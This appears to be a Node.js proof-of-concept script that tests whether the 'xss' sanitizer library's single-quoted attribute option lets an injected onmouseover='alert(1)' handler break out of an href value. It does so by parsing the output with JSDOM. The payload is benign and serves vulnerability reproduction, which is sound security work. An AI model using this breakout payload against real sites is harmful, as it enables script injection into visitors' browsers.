import { createRequire } from "node:module";

const require = createRequire(new URL("../lib-repro/package.json", import.meta.url));
const xss = require("xss");
const { JSDOM } = require("jsdom");

const input = `<a href="http://x/' onmouseover='alert(1)">x</a>`;
const doubleQuoted = xss(input);
const singleQuoted = xss(input, { singleQuotedAttributeValue: true });
const anchor = new JSDOM(singleQuoted).window.document.querySelector("a");
console.log("input          =>", input);
console.log("default        =>", doubleQuoted);
console.log("single-quoted  =>", singleQuoted);
console.log("parsed href    =>", anchor.getAttribute("href"));
console.log("parsed handler =>", anchor.getAttribute("onmouseover"));
